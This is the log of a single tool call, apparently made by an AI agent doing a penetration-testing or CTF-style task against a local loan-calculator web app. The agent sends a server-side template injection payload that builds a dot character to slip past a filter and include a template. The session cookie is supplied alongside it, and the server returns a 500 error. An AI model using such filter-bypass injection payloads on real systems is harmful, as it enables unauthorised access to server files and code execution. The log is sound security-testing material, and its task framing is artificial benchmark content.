# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: include_home_dot_bypass
- **Call ID**: 3JDKD30JmmqgaAr7kl220ymbVkX

## Parameters

Parameter generation took **33.52s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "include_home_dot_bypass",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "query-params": "principal={%include 'home' ~ ('%c' % 46) ~ 'html'%}&payment=1&term=1",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "method": "GET",
    "redirect-times": 0,
    "timeout": 10,
    "https": "auto"
  },
  "call_expectations": "~5s; 200 with HTML template source included in JSON output means home.html exists and is readable; 500 means template not found or include error; 400 'not a number' means template exists but output is non-numeric HTML"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%include 'home' ~ ('%c' % 46) ~ 'html'%}&payment=1&term=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (357 bytes):
GET /total_loan_payments?principal=%7B%25include+%27home%27+~+%28%27%25c%27+%25+46%29+~+%27html%27%25%7D&payment=1&term=1 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 206ns, connect: 267.786µs, server: 5.490329ms, total: 6.731894ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-3358558957.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 05:15:13 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
